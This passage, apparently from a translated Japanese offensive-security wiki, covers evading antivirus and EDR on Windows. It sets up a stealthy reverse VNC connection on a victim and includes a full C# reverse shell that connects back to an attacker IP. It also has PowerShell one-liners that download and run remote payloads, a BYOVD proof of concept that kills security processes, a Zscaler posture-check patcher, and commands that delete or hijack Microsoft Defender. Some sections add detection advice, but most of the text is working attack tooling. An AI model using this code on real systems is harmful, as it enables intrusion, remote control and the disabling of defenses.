こちらからダウンロードします：[http://www.uvnc.com/downloads/ultravnc.html](http://www.uvnc.com/downloads/ultravnc.html)（セットアップではなく、binのダウンロードを選んでください）

**ホスト側**：_**winvnc.exe**_ を実行して、サーバーを設定します：

- _Disable TrayIcon_ オプションを有効にします
- _VNC Password_ にパスワードを設定します
- _表示専用パスワード_ にパスワードを設定する

バイナリの _**winvnc.exe**_ と、**新たに**作成されたファイル _**UltraVNC.ini**_ を**被害者**の中に移動する

#### <span class="translation-source-anchor" id="reverse-connection"></span>**リバース接続**

**攻撃者**は、自分の**ホスト**上でバイナリ`vncviewer.exe -listen 5900`を**実行**し、リバース**VNC接続**を受け付けられるように**準備**しておきます。次に、**被害者**側で、winvncデーモンを`winvnc.exe -run`で起動し、`winwnc.exe [-autoreconnect] -connect <attacker_ip>::5900`を実行します

**警告：** ステルス性を保つには、いくつかしてはいけないことがあります

- すでに実行中の場合は`winvnc`を起動しないでください。起動すると[ポップアップ](https://i.imgur.com/1SROTTl.png)が表示されます。`tasklist | findstr winvnc`で実行中か確認してください
- 同じディレクトリに`UltraVNC.ini`がない状態で`winvnc`を起動しないでください。[設定ウィンドウ](https://i.imgur.com/rfMQWcf.png)が開いてしまいます
- ヘルプを表示するために`winvnc -h`を実行しないでください。[ポップアップ](https://i.imgur.com/oc18wcu.png)が表示されます

### GreatSCT

こちらからダウンロードしてください：[https://github.com/GreatSCT/GreatSCT](https://github.com/GreatSCT/GreatSCT)

```
git clone https://github.com/GreatSCT/GreatSCT.git
cd GreatSCT/setup/
./setup.sh
cd ..
./GreatSCT.py
```

GreatSCT内：

```
use 1
list #Listing available payloads
use 9 #rev_tcp.py
set lhost 10.10.14.0
sel lport 4444
generate #payload is the default name
#This will generate a meterpreter xml and a rcc file for msfconsole
```

次に`msfconsole -r file.rc`で**リスナーを起動**し、以下を使って**XMLペイロード**を**実行**します：

```
C:\Windows\Microsoft.NET\Framework\v4.0.30319\msbuild.exe payload.xml
```

**現在のDefenderは、プロセスを非常に速く終了させます。**

インラインでコンパイルするのではなく、コンパイル済みの .NET DLL から読み込む MSBuild タスクについては、[MSBuild のコンパイル済み .NET タスク](../generic-hacking/reverse-shells/windows.md#precompiled-net-tasks)を参照してください。

### <span class="translation-source-anchor" id="compiling-our-own-reverse-shell"></span>独自のリバースシェルをコンパイルする

https://medium.com/@Bank_Security/undetectable-c-c-reverse-shells-fab4c0ec4f15

#### <span class="translation-source-anchor" id="first-c-revershell"></span>最初のC#リバースシェル

次のようにコンパイルします:

```
c:\windows\Microsoft.NET\Framework\v4.0.30319\csc.exe /t:exe /out:back2.exe C:\Users\Public\Documents\Back1.cs.txt
```

次のように使用します：

```
back.exe <ATTACKER_IP> <PORT>
```

```csharp
// From https://gist.githubusercontent.com/BankSecurity/55faad0d0c4259c623147db79b2a83cc/raw/1b6c32ef6322122a98a1912a794b48788edf6bad/Simple_Rev_Shell.cs
using System;
using System.Text;
using System.IO;
using System.Diagnostics;
using System.ComponentModel;
using System.Linq;
using System.Net;
using System.Net.Sockets;


namespace ConnectBack
{
	public class Program
	{
		static StreamWriter streamWriter;

		public static void Main(string[] args)
		{
			using(TcpClient client = new TcpClient(args[0], System.Convert.ToInt32(args[1])))
			{
				using(Stream stream = client.GetStream())
				{
					using(StreamReader rdr = new StreamReader(stream))
					{
						streamWriter = new StreamWriter(stream);

						StringBuilder strInput = new StringBuilder();

						Process p = new Process();
						p.StartInfo.FileName = "cmd.exe";
						p.StartInfo.CreateNoWindow = true;
						p.StartInfo.UseShellExecute = false;
						p.StartInfo.RedirectStandardOutput = true;
						p.StartInfo.RedirectStandardInput = true;
						p.StartInfo.RedirectStandardError = true;
						p.OutputDataReceived += new DataReceivedEventHandler(CmdOutputDataHandler);
						p.Start();
						p.BeginOutputReadLine();

						while(true)
						{
							strInput.Append(rdr.ReadLine());
							//strInput.Append("\n");
							p.StandardInput.WriteLine(strInput);
							strInput.Remove(0, strInput.Length);
						}
					}
				}
			}
		}

		private static void CmdOutputDataHandler(object sendingProcess, DataReceivedEventArgs outLine)
        {
            StringBuilder strOutput = new StringBuilder();

            if (!String.IsNullOrEmpty(outLine.Data))
            {
                try
                {
                    strOutput.Append(outLine.Data);
                    streamWriter.WriteLine(strOutput);
                    streamWriter.Flush();
                }
                catch (Exception err) { }
            }
        }

	}
}
```

### <span class="translation-source-anchor" id="c-using-compiler"></span>C#コンパイラーの使用

```
C:\Windows\Microsoft.NET\Framework\v4.0.30319\Microsoft.Workflow.Compiler.exe REV.txt.txt REV.shell.txt
```

[REV.txt：https://gist.github.com/BankSecurity/812060a13e57c815abe21ef04857b066](https://gist.github.com/BankSecurity/812060a13e57c815abe21ef04857b066)

[REV.shell：https://gist.github.com/BankSecurity/f646cb07f2708b2b3eabea21e05a2639](https://gist.github.com/BankSecurity/f646cb07f2708b2b3eabea21e05a2639)

自動ダウンロードと実行：

```csharp
64bit:
powershell -command "& { (New-Object Net.WebClient).DownloadFile('https://gist.githubusercontent.com/BankSecurity/812060a13e57c815abe21ef04857b066/raw/81cd8d4b15925735ea32dff1ce5967ec42618edc/REV.txt', '.\REV.txt') }" && powershell -command "& { (New-Object Net.WebClient).DownloadFile('https://gist.githubusercontent.com/BankSecurity/f646cb07f2708b2b3eabea21e05a2639/raw/4137019e70ab93c1f993ce16ecc7d7d07aa2463f/Rev.Shell', '.\Rev.Shell') }" && C:\Windows\Microsoft.Net\Framework64\v4.0.30319\Microsoft.Workflow.Compiler.exe REV.txt Rev.Shell

32bit:
powershell -command "& { (New-Object Net.WebClient).DownloadFile('https://gist.githubusercontent.com/BankSecurity/812060a13e57c815abe21ef04857b066/raw/81cd8d4b15925735ea32dff1ce5967ec42618edc/REV.txt', '.\REV.txt') }" && powershell -command "& { (New-Object Net.WebClient).DownloadFile('https://gist.githubusercontent.com/BankSecurity/f646cb07f2708b2b3eabea21e05a2639/raw/4137019e70ab93c1f993ce16ecc7d7d07aa2463f/Rev.Shell', '.\Rev.Shell') }" && C:\Windows\Microsoft.Net\Framework\v4.0.30319\Microsoft.Workflow.Compiler.exe REV.txt Rev.Shell
```


{{#ref}}
https://gist.github.com/BankSecurity/469ac5f9944ed1b8c39129dc0037bb8f
{{#endref}}

C#難読化ツール一覧：[https://github.com/NotPrab/.NET-Obfuscator](https://github.com/NotPrab/.NET-Obfuscator)

### C++

```
sudo apt-get install mingw-w64

i686-w64-mingw32-g++ prometheus.cpp -o prometheus.exe -lws2_32 -s -ffunction-sections -fdata-sections -Wno-write-strings -fno-exceptions -fmerge-all-constants -static-libstdc++ -static-libgcc
```

- [https://github.com/paranoidninja/ScriptDotSh-MalwareDevelopment/blob/master/prometheus.cpp](https://github.com/paranoidninja/ScriptDotSh-MalwareDevelopment/blob/master/prometheus.cpp)
- [https://astr0baby.wordpress.com/2013/10/17/customizing-custom-meterpreter-loader/](https://astr0baby.wordpress.com/2013/10/17/customizing-custom-meterpreter-loader/)
- [https://www.blackhat.com/docs/us-16/materials/us-16-Mittal-AMSI-How-Windows-10-Plans-To-Stop-Script-Based-Attacks-And-How-Well-It-Does-It.pdf](https://www.blackhat.com/docs/us-16/materials/us-16-Mittal-AMSI-How-Windows-10-Plans-To-Stop-Script-Based-Attacks-And-How-Well-It-Does-It.pdf)
- [https://github.com/l0ss/Grouper2](https://github.com/l0ss/Grouper2)
- [http://www.labofapenetrationtester.com/2016/05/practical-use-of-javascript-and-com-for-pentesting.html](http://www.labofapenetrationtester.com/2016/05/practical-use-of-javascript-and-com-for-pentesting.html)
- [http://niiconsulting.com/checkmate/2018/06/bypassing-detection-for-a-reverse-meterpreter-shell/](http://niiconsulting.com/checkmate/2018/06/bypassing-detection-for-a-reverse-meterpreter-shell/)

### <span class="translation-source-anchor" id="using-python-for-build-injectors-example"></span>Pythonを使ったビルドインジェクターの例：

- [https://github.com/cocomelonc/peekaboo](https://github.com/cocomelonc/peekaboo)

### <span class="translation-source-anchor" id="other-tools"></span>その他のツール

```bash
# Veil Framework:
https://github.com/Veil-Framework/Veil

# Shellter
https://www.shellterproject.com/download/

# Sharpshooter
# https://github.com/mdsecactivebreach/SharpShooter
# Javascript Payload Stageless:
SharpShooter.py --stageless --dotnetver 4 --payload js --output foo --rawscfile ./raw.txt --sandbox 1=contoso,2,3

# Stageless HTA Payload:
SharpShooter.py --stageless --dotnetver 2 --payload hta --output foo --rawscfile ./raw.txt --sandbox 4 --smuggle --template mcafee

# Staged VBS:
SharpShooter.py --payload vbs --delivery both --output foo --web http://www.foo.bar/shellcode.payload --dns bar.foo --shellcode --scfile ./csharpsc.txt --sandbox 1=contoso --smuggle --template mcafee --dotnetver 4

# Donut:
https://github.com/TheWover/donut

# Vulcan
https://github.com/praetorian-code/vulcan
```

### <span class="translation-source-anchor" id="more"></span>詳細

- [https://github.com/Seabreg/Xeexe-TopAntivirusEvasion](https://github.com/Seabreg/Xeexe-TopAntivirusEvasion)

## <span class="translation-source-anchor" id="bring-your-own-vulnerable-driver-byovd--killing-avedr-from-kernel-space"></span>脆弱なドライバーの持ち込み（BYOVD）—カーネル空間からAV/EDRを停止

Storm-2603は、ランサムウェアを展開する前にエンドポイント保護を無効化するため、**Antivirus Terminator**として知られる小型のコンソールユーティリティを利用しました。このツールは**脆弱ながら署名済みの独自ドライバー**を持ち込み、それを悪用して、Protected-Process-Light（PPL）対応のAVサービスでさえ阻止できない特権付きカーネル操作を実行します。<sup>[[12]](#references)</sup>

主なポイント
1. **署名済みドライバー**：ディスクに配置されるファイル名は`ServiceMouse.sys`ですが、実体はAntiy Labsの「System In-Depth Analysis Toolkit」に含まれる、正規の署名付きドライバー`AToolsKrnl64.sys`です。有効なMicrosoft署名が付いているため、ドライバー署名の強制（DSE）が有効でも読み込まれます。
2. **サービスのインストール**：
   ```powershell
   sc create ServiceMouse type= kernel binPath= "C:\Windows\System32\drivers\ServiceMouse.sys"
   sc start  ServiceMouse
   ```
   1行目でドライバーを**カーネルサービス**として登録し、2行目で起動します。これにより、ユーザーランドから`\\.\ServiceMouse`にアクセスできるようになります。
3. ドライバーが公開する**IOCTL**
   | IOCTLコード | 機能                              |
   |-----------:|-----------------------------------------|
   | `0x99000050` | PIDを指定して任意のプロセスを終了する（Defender/EDRサービスの停止に使用） |
   | `0x990000D0` | ディスク上の任意のファイルを削除する |
   | `0x990001D0` | ドライバーをアンロードしてサービスを削除する |

   最小限のC言語による概念実証：
   ```c
   #include <windows.h>
   
   int main(int argc, char **argv){
       DWORD pid = strtoul(argv[1], NULL, 10);
       HANDLE hDrv = CreateFileA("\\\\.\\ServiceMouse", GENERIC_READ|GENERIC_WRITE, 0, NULL, OPEN_EXISTING, 0, NULL);
       DeviceIoControl(hDrv, 0x99000050, &pid, sizeof(pid), NULL, 0, NULL, NULL);
       CloseHandle(hDrv);
       return 0;
   }
   ```
4. **動作する理由**：BYOVDはユーザーモードの保護を完全に回避します。カーネルで実行されるコードは、PPL/PP、ELAMなどの強化機能に関係なく、*保護された*プロセスを開いて終了させたり、カーネルオブジェクトを改ざんしたりできます。

検出／緩和
• Microsoftの脆弱なドライバーのブロックリスト（`HVCI`、`Smart App Control`）を有効にし、Windowsが`AToolsKrnl64.sys`を読み込まないようにします。
• 新しい*カーネル*サービスの作成を監視し、誰でも書き込み可能なディレクトリからドライバーが読み込まれた場合や、許可リストにない場合に警告を出します。
•  ユーザーモードからカスタムデバイスオブジェクトへのハンドルが開かれた後、不審な`DeviceIoControl`呼び出しが行われていないか監視します。

### <span class="translation-source-anchor" id="bypassing-zscaler-client-connector-posture-checks-via-on-disk-binary-patching"></span>ディスク上のバイナリをパッチしてZscaler Client Connectorのポスチャチェックを回避

Zscalerの**Client Connector**は、デバイスのポスチャルールをローカルで適用し、その結果を他のコンポーネントに伝える際にWindows RPCに依存しています。設計上の弱点が2つあるため、完全な回避が可能です。

1. ポスチャ評価は**完全にクライアント側**で行われます（サーバーに送信されるのはブール値です）。
2. 内部RPCエンドポイントは、接続元の実行ファイルが**Zscalerによって署名されている**こと（`WinVerifyTrust`経由）だけを検証します。<sup>[[11]](#references)</sup>

**ディスク上の署名済みバイナリ4つにパッチを適用する**ことで、両方の仕組みを無効化できます。

| バイナリ | 元のロジックをパッチ適用 | 結果 |
|--------|------------------------|---------|
| `ZSATrayManager.exe` | `devicePostureCheck() → return 0/1` | 常に`1`を返すため、すべてのチェックが準拠と判定される |
| `ZSAService.exe` | `WinVerifyTrust`への間接呼び出し | NOPに置き換え ⇒ 署名のないプロセスも含め、あらゆるプロセスがRPCパイプにバインド可能 |
| `ZSATrayHelper.dll` | `verifyZSAServiceFileSignature()` | `mov eax,1 ; ret`に置き換え |
| `ZSATunnel.exe` | トンネルの整合性チェック | 短絡処理 |

パッチ適用ツールの最小限の抜粋：

```python
pattern = bytes.fromhex("44 89 AC 24 80 02 00 00")
replacement = bytes.fromhex("C6 84 24 80 02 00 00 01")  # force result = 1

with open("ZSATrayManager.exe", "r+b") as f:
    data = f.read()
    off = data.find(pattern)
    if off == -1:
        print("pattern not found")
    else:
        f.seek(off)
        f.write(replacement)
```

元のファイルを置き換えてサービススタックを再起動した後：

* ポスチャチェックは**すべて**、**緑／準拠**と表示されます。
* 署名のないバイナリや改変されたバイナリでも、名前付きパイプのRPCエンドポイント（例：`\\RPC Control\\ZSATrayManager_talk_to_me`）を開けるようになります。
* 侵害されたホストは、Zscalerポリシーで定義された内部ネットワークに無制限にアクセスできるようになります。

このケーススタディは、クライアント側だけで行われる信頼判定と単純な署名チェックが、数バイトのパッチで回避できることを示しています。

## <span class="translation-source-anchor" id="microsoft-defender-btrsys-trusted-functionality-abuse"></span>Microsoft Defender `BTR.sys`の信頼された機能の悪用

Defenderの**起動時削除**ドライバーは、従来型のBYOVDに対する有用な反例です。`BTR.sys`は、メモリ破損の脆弱性もIOCTLインターフェースも持たない、Microsoft署名済みの正規の修復コンポーネントです。管理者アクセス権と`SeLoadDriverPrivilege`を取得した後、攻撃者は代わりに非公開の修復トランザクションを偽造し、本来想定されたRing-0でのファイル／レジストリ操作を実行できます。これは**侵害後にAV／EDRを無効化するための手段であり、初期アクセスや権限昇格ではありません**》。また、目立つサードパーティ製ドライバーを持ち込む代わりに、対象自身の`MpEngine.dll`にある`BOOTTIMETOOL`リソースからドライバーを抽出できます。<sup>[[36]](#references)</sup>

### <span class="translation-source-anchor" id="staging-the-one-shot-driver"></span>ワンショットドライバーのステージング

Defenderは通常、ランダムな`[a-z]{8}.sys`ファイルとしてリソースを配置し、同様の名前のカーネルサービスを登録します。`DriverEntry`はサービスの`Args`値を読み取り、参照されているNTFS ADSを開き、アクションリストを復号して検証し、フィードバックを書き込み、実行が成功すると`0xC0000056`（`STATUS_DELETE_PENDING`）を返すため、ドライバーは常駐せずにアンロードされます。偽装されたサービスには、次の特徴的な値があります。<sup>[[36]](#references)[[37]](#references)</sup>

```text
Type         = 1
Start        = 1
ErrorControl = 0
ImagePath    = \??\C:\Windows\System32\drivers\<random>.sys
Group        = Boot Bus Extender
Args         = C:\Windows\System32\drivers\<random>.sys:changelist
```

`:changelist`ストリームには、RC4で暗号化された単一のブロブが含まれます。解析対象のビルドでは固定の256バイトキーが再利用されるため、暗号化は認可の境界にはなりません。有効な平文は、24バイトのグローバルヘッダー（`Magic=0xFEE1DEAD`、`Version=2`、`PayloadOffset=0x10`、ヘッダーCRC、ペイロードから導出されたトランザクションID）に続いて、NUL終端のUTF-16フィードバックパスと任意個数の項目で構成されます。各項目は、16バイトのヘッダー（`DataSize`、`Action`、`HeaderCRC`、`DataCRC`）と、アクション固有のデータで構成され、末尾は**必ず4バイトのNUL**です。各ヘッダー／データ領域は、CRC-32多項式`0xEDB88320`、初期状態`0xFFFFFFFF`、および**最終XORなし**（`~CRC32`）で個別に検証されます。CRC状態は領域ごとにリセットされます。<sup>[[36]](#references)[[37]](#references)</sup>

受け付けられるアクションIDによって、次のカーネルプリミティブが利用可能になります。<sup>[[36]](#references)[[37]](#references)</sup>

| ID | 項目データ | 結果 |
| --- | --- | --- |
| 1 | `[UTF-16 path]` | ロックされたファイルを含むファイルを削除する |
| 2 | `[UTF-16 path]` | 空のディレクトリを削除する |
| 3 | `[Flags][source][destination]` | 攻撃者が選択した保護対象パスにファイルを移動する。移動先が空の場合は削除する |
| 4 | `[Flags][key path]` | レジストリキーを再帰的に削除する |
| 5 | `[Flags][key path + "\\" + value]` | レジストリ値を削除する |
| 6 | `[Flags][type][size][key path + "\\" + value][data]` | レジストリ値を作成／更新し、存在しないキーのパスも作成する |

アクション5と6では、転送データ上のキー／値の区切り文字は**連続する2つのバックスラッシュ**です。一般的な形式のパスでは正しく分割されません。フィードバックファイルはおおむね要求内容を反映しますが、各項目の先頭4バイトのデータは、実行結果の`NTSTATUS`になります。先頭にフラグフィールドがないアクション1と2では、BTRはステータス用の領域を確保するため、パスを末尾の4つの予約バイトにずらします。<sup>[[36]](#references)</sup>

### <span class="translation-source-anchor" id="btr_cli-workflow-and-early-boot-window"></span>`BTR_CLI`のワークフローと起動初期の実行可能時間帯

[`BTR_CLI`](https://github.com/Dump-GUY/BTR_CLI)は、ローカルのDefenderから`BTR.sys`を抽出し、`<random>.sys:changelist`とフィードバックストリームを作成し、連結されたアクションをシリアライズ、チェックサム計算、暗号化し、サービスのレジストリキーを直接作成した後、`-trigger now`の場合は`NtLoadDriver`を呼び出し、`-trigger boot`の場合はシステム起動時に開始するドライバーとして残します。レジストリに直接ステージングすることで通常のSCMの`CreateServiceW`経路を回避するため、サービスインストールのイベントID 7045は**記録されません**。起動時にトリガーされるアーティファクトは、後から`BTR_CLI.exe -cleanup <service_name>`で削除できます。<sup>[[36]](#references)[[37]](#references)</sup>

```powershell
# Runtime: remove protected security-service registrations from Ring 0
BTR_CLI.exe -chain -item "4|HKLM\SYSTEM\CurrentControlSet\Services\WdFilter" -item "4|HKLM\SYSTEM\CurrentControlSet\Services\WinDefend" -trigger now

# Boot: delete a security driver before its user-mode protection stack starts
BTR_CLI.exe -a 1 -s "C:\Windows\System32\drivers\wd\WdFilter.sys" -trigger boot
```

`Start=0`は使用できません。BTRは、ストレージスタックと`SystemRoot`リンクの準備が整う前に、`DriverEntry`からファイル I/O を実行するためです。代わりに`Start=1`と優先度の高い`Boot Bus Extender`グループを組み合わせると、フェーズ 1 で実行されます。NTFSは使用できますが、多くのシステム起動時セキュリティドライバーやユーザーモードのEDRサービスはまだ初期化されていません。`WdFilter`などのブート起動フィルターはすでに読み込まれている可能性がありますが、BTRは次回起動前にそのバイナリやサービス構成を削除でき、SCMがサービス実行ファイルを起動する前に削除することもできます。BTRはブート起動時の評価後に実行され、有効なMicrosoft署名を持つため、ELAMではこの隙間を塞げません。<sup>[[36]](#references)</sup>

複数のアクションが1つのトランザクション内で実行されます。PoCは、ハードコードされた`\SystemRoot\Temp\BootClean.log`に対するアクション1を先頭に追加します。BTRはこのログを作成した後、自身の削除要求を処理し、アンロード前にログを削除します。これにより証拠が減少します。また、フィードバックを`<random>.sys:<random>.dat`に置けば、ドライバーと両方のストリームをまとめて削除できます。<sup>[[36]](#references)[[37]](#references)</sup>

### <span class="translation-source-anchor" id="high-signal-detection-correlations"></span>高シグナルの検出相関

署名のみを対象とするルールやMicrosoftの脆弱なドライバーのブロックリストでは、BTRの本来の機能の悪用に対処できません。正規のDefender系統と任意のランチャーを区別しつつ、次のような振る舞いの相関を優先してください。<sup>[[36]](#references)</sup>

- **Sysmon 15：** `.sys:changelist`の作成は、BTRのステージングで必ず発生します。同じ`.sys`に付加された`.dat` ADSは、正規のDefenderが通常フィードバックを`C:\ProgramData\Microsoft\Windows Defender\Scans\RebootActions\`以下に配置することを踏まえると、特に疑わしいものです。
- **System 7045を伴わないSysmon 12/13：** `HKLM\SYSTEM\CurrentControlSet\Services\<random>`を直接作成し、`Args=...:changelist`および`Group=Boot Bus Extender`を含むイベントを、対応するSCMインストールイベントがない場合に相関させます。
- **Sysmon 6 → 23：** Defender以外の系統から既知のBTRドライバーが読み込まれ、その後、特にセキュリティ関連のバイナリが`System`/PID 4によって削除された場合に相関させます。
- **Sysmon 11 → 23：** `System`/PID 4による`\SystemRoot\Temp\BootClean.log`の短時間での作成と削除を検出します。
- `SeLoadDriverPrivilege`の割り当てと有効化を制限・監査してください。セキュリティツールのドライバーを`cmd.exe`、PowerShell、または不明なプロセスがステージングする場合、Microsoft署名だけでは信頼性を判断できません。

## <span class="translation-source-anchor" id="abusing-protected-process-light-ppl-to-tamper-avedr-with-lolbins"></span>LOLBINを使ったAV/EDR改ざんのためのProtected Process Light（PPL）悪用

Protected Process Light（PPL）は署名者／レベルの階層を適用し、同等以上の保護レベルを持つプロセスだけが、互いに改ざんできるようにします。攻撃者の観点では、PPL対応バイナリを正規の方法で起動し、その引数を制御できれば、ログ記録などの無害な機能を、制約付きの AV/EDRが使用する保護ディレクトリに対する、PPLを利用した書き込みプリミティブに変えられます。<sup>[[16]](#references)[[17]](#references)[[18]](#references)[[19]](#references)[[20]](#references)</sup>

プロセスをPPLとして実行する条件
- 対象のEXE（および読み込まれるすべてのDLL）は、PPL対応のEKUで署名されている必要があります。
- プロセスは、次のフラグを指定してCreateProcessで作成する必要があります。`EXTENDED_STARTUPINFO_PRESENT | CREATE_PROTECTED_PROCESS`。
- バイナリの署名者に適合する保護レベルを指定する必要があります（たとえば、マルウェア対策署名者には`PROTECTION_LEVEL_ANTIMALWARE_LIGHT`、Windows署名者には`PROTECTION_LEVEL_WINDOWS`）。レベルが適切でない場合、作成に失敗します。

PP/PPLとLSASS保護のより広範な概要については、こちらもご覧ください。

{{#ref}}
stealing-credentials/credentials-protections.md
{{#endref}}

ランチャー用ツール
- オープンソースのヘルパー：CreateProcessAsPPL（保護レベルを選択し、引数をターゲットのEXEに渡す）：
  - [https://github.com/2x7EQ13/CreateProcessAsPPL](https://github.com/2x7EQ13/CreateProcessAsPPL)<sup>[[19]](#references)</sup>
- 使用パターン：

```text
CreateProcessAsPPL.exe <level 0..4> <path-to-ppl-capable-exe> [args...]
# example: spawn a Windows-signed component at PPL level 1 (Windows)
CreateProcessAsPPL.exe 1 C:\Windows\System32\ClipUp.exe <args>
# example: spawn an anti-malware signed component at level 3
CreateProcessAsPPL.exe 3 <anti-malware-signed-exe> <args>
```

LOLBINプリミティブ：ClipUp.exe
- 署名済みシステムバイナリの`C:\Windows\System32\ClipUp.exe`は、自身を子プロセスとして起動し、呼び出し元が指定したパスにログファイルを書き込むパラメーターを受け付けます。
- PPLプロセスとして起動すると、PPLの権限でファイルが書き込まれます。
- ClipUpはスペースを含むパスを解析できません。通常は保護されている場所を指定するには、8.3形式の短いパスを使用してください。

8.3形式の短いパスを扱うヘルパー
- 短い名前を一覧表示する：各親ディレクトリで`dir /x`を実行します。
- cmdで短いパスを導出：`for %A in ("C:\ProgramData\Microsoft\Windows Defender\Platform") do @echo %~sA`

悪用チェーン（概要）
1) ランチャー（CreateProcessAsPPLなど）を使用し、`CREATE_PROTECTED_PROCESS`を指定して、PPL対応のLOLBIN（ClipUp）を起動します。
2) ClipUpのログパス引数を渡し、保護されたAVディレクトリ（Defender Platformなど）にファイルを作成させます。必要に応じて8.3形式の短い名前を使用してください。
3) ターゲットのバイナリが実行中にAVによって通常開かれている、またはロックされている場合（MsMpEng.exeなど）は、AVの起動前に書き込みが行われるよう、先に確実に実行される自動起動サービスをインストールして、起動時に書き込みをスケジュールします。Process Monitor（起動ログ）で起動順序を検証してください。
4) 再起動時、AVがバイナリをロックする前にPPLの権限で書き込みが行われ、ターゲットファイルが破損して起動できなくなります。

実行例（安全のためパスを伏せ字・短縮）：

```text
# Run ClipUp as PPL at Windows signer level (1) and point its log to a protected folder using 8.3 names
CreateProcessAsPPL.exe 1 C:\Windows\System32\ClipUp.exe -ppl C:\PROGRA~3\MICROS~1\WINDOW~1\Platform\<ver>\samplew.dll
```

注意事項と制約
- ClipUpが書き込む内容は配置場所を除いて制御できません。このプリミティブは、正確な内容の注入ではなく、破損させる用途に適しています。
- サービスのインストール・起動と再起動には、ローカル管理者またはSYSTEMの権限が必要です。
- タイミングが重要です。ターゲットが開かれていてはいけません。起動時に実行すれば、ファイルロックを回避できます。

検出
- 起動前後に、通常とは異なる引数を伴う`ClipUp.exe`のプロセス生成。特に、標準的でないランチャーを親プロセスとする場合に注意してください。
- 疑わしいバイナリを自動起動するよう設定され、Defender/AVより常に先に起動する新規サービス。Defenderの起動失敗に先立つサービスの作成・変更を調査してください。
- DefenderのバイナリやPlatformディレクトリのファイル整合性を監視し、保護プロセスのフラグを持つプロセスによる予期しないファイルの作成・変更を検出します。
- ETW/EDRテレメトリ：`CREATE_PROTECTED_PROCESS`を指定して作成されたプロセスや、AV以外のバイナリによる異常なPPLレベルの使用を探します。

緩和策
- WDAC/コード整合性: PPLとして実行できる署名済みバイナリと、その親プロセスを制限し、正当な状況以外でのClipUpの起動をブロックします。
- サービスの衛生管理: 自動起動サービスの作成・変更を制限し、起動順序の操作を監視します。
- Defenderの改ざん防止と早期起動保護が有効になっていることを確認し、バイナリの破損を示す起動エラーを調査します。
- 環境との互換性がある場合は、セキュリティツールを配置したボリュームで8.3形式の短いファイル名の生成を無効にすることを検討してください（十分にテストしてください）。

## <span class="translation-source-anchor" id="tampering-microsoft-defender-via-platform-version-folder-symlink-hijack"></span>プラットフォームバージョンフォルダーのシンボリックリンク乗っ取りによるMicrosoft Defenderの改ざん

Windows Defenderは、次の場所にあるサブフォルダーを列挙して、実行に使用するプラットフォームを選択します:
- `C:\ProgramData\Microsoft\Windows Defender\Platform\`

最も大きい辞書順のバージョン文字列（例: `4.18.25070.5-0`）を持つサブフォルダーを選び、そこからDefenderのサービスプロセスを起動します（それに応じてサービスとレジストリのパスを更新します）。この選択では、ディレクトリの再解析ポイント（シンボリックリンク）を含むディレクトリエントリが信頼されます。管理者はこれを利用してDefenderを攻撃者が書き込み可能なパスにリダイレクトし、DLLサイドローディングやサービス妨害を実現できます。<sup>[[21]](#references)[[22]](#references)</sup>

前提条件
- ローカル管理者（Platformフォルダー内にディレクトリやシンボリックリンクを作成するために必要）
- 再起動、またはDefenderプラットフォームの再選択を実行させる手段（起動時のサービス再起動）
- 必要なのは標準搭載ツール（mklink）のみ

動作する理由
- Defenderは自身のフォルダーへの書き込みをブロックしますが、プラットフォームの選択ではディレクトリエントリを信頼し、対象のパスが保護された信頼できる場所に解決されるかを検証せずに、辞書順で最も大きいバージョンを選びます。

手順（例）
1) 書き込み可能な現在のプラットフォームフォルダーの複製を用意します。例: `C:\TMP\AV`:
```cmd
set SRC="C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.25070.5-0"
set DST="C:\TMP\AV"
robocopy %SRC% %DST% /MIR
```
2) Platform内に、作成したフォルダーを指す、より高いバージョン番号のディレクトリシンボリックリンクを作成します:
```cmd
mklink /D "C:\ProgramData\Microsoft\Windows Defender\Platform\5.18.25070.5-0" "C:\TMP\AV"
```
3) 選択を実行させます（再起動を推奨）:
```cmd
shutdown /r /t 0
```
4) MsMpEng.exe（WinDefend）がリダイレクト先のパスから実行されていることを確認します:
```powershell
Get-Process MsMpEng | Select-Object Id,Path
# or
wmic process where name='MsMpEng.exe' get ProcessId,ExecutablePath
```
新しいプロセスのパスが`C:\TMP\AV\`以下になり、サービス構成とレジストリにもその場所が反映されていることを確認します。

侵害後の選択肢
- DLLサイドローディング／コード実行: Defenderがアプリケーションディレクトリから読み込むDLLを配置または置き換え、Defenderのプロセス内でコードを実行します。上のセクションを参照してください: [DLLサイドローディングとプロキシ化](#dll-sideloading--proxying)。
- サービスの停止／妨害：バージョンシンボリックリンクを削除すると、次回起動時に設定されたパスが解決できず、Defenderが起動に失敗します：
```cmd
rmdir "C:\ProgramData\Microsoft\Windows Defender\Platform\5.18.25070.5-0"
```

> [!TIP]
> この手法単独では権限昇格はできず、管理者権限が必要です。

## <span class="translation-source-anchor" id="apiiat-hooking--call-stack-spoofing-with-pic-crystal-kit-style"></span>PICによるAPI/IATフックとコールスタックスプーフィング（Crystal Kit風）

レッドチームは、Import Address Table（IAT）をフックし、選択したAPIを攻撃者が制御する位置独立コード（PIC）経由で呼び出すことで、実行時の回避処理をC2インプラントから標的モジュール自体へ移せます。これにより、多くのキットが公開する限られたAPI（例：CreateProcessA）を超えて回避手法を一般化し、同じ保護をBOFや侵害後のDLLにも適用できます。<sup>[[3]](#references)[[4]](#references)[[5]](#references)</sup>

概要
- リフレクティブローダー（先頭に付加する方式またはコンパニオン方式）を使い、標的モジュールと一緒にPIC blobを配置します。PICは自己完結型で、位置独立である必要があります。
- ホストDLLの読み込み時に、そのIMAGE_IMPORT_DESCRIPTORを走査し、対象のインポート（例：CreateProcessA/W、CreateThread、LoadLibraryA/W、VirtualAlloc）のIATエントリを、薄いPICラッパーを指すように書き換えます。
- 各PICラッパーは、実際のAPIアドレスへ末尾呼び出しする前に回避処理を実行します。一般的な回避処理には次のものがあります：
  - 呼び出しの前後でメモリをマスク／アンマスクする（例：ビーコン領域を暗号化する、RWX→RXに変更する、ページ名／権限を変更する）
  - コールスタックスプーフィング：無害に見えるスタックを構築し、対象APIへ移行することで、コールスタック解析で想定どおりのフレームが解決されるようにします。<sup>[[9]](#references)</sup>
- 互換性を確保するため、Aggressorスクリプト（または同等のもの）が、Beacon、BOF、侵害後DLLに対してフックするAPIを登録できるインターフェースを公開します。

ここでIATフックを使う理由
- フック対象のインポートを使うコードであれば動作し、ツールのコードを変更したり、特定のAPIをプロキシするためにBeaconに依存したりする必要がありません。
- 侵害後DLLにも対応：LoadLibrary*をフックすれば、モジュールの読み込み（例：System.Management.Automation.dll、clr.dll）を傍受し、そのAPI呼び出しにも同じメモリマスキング／スタック回避を適用できます。
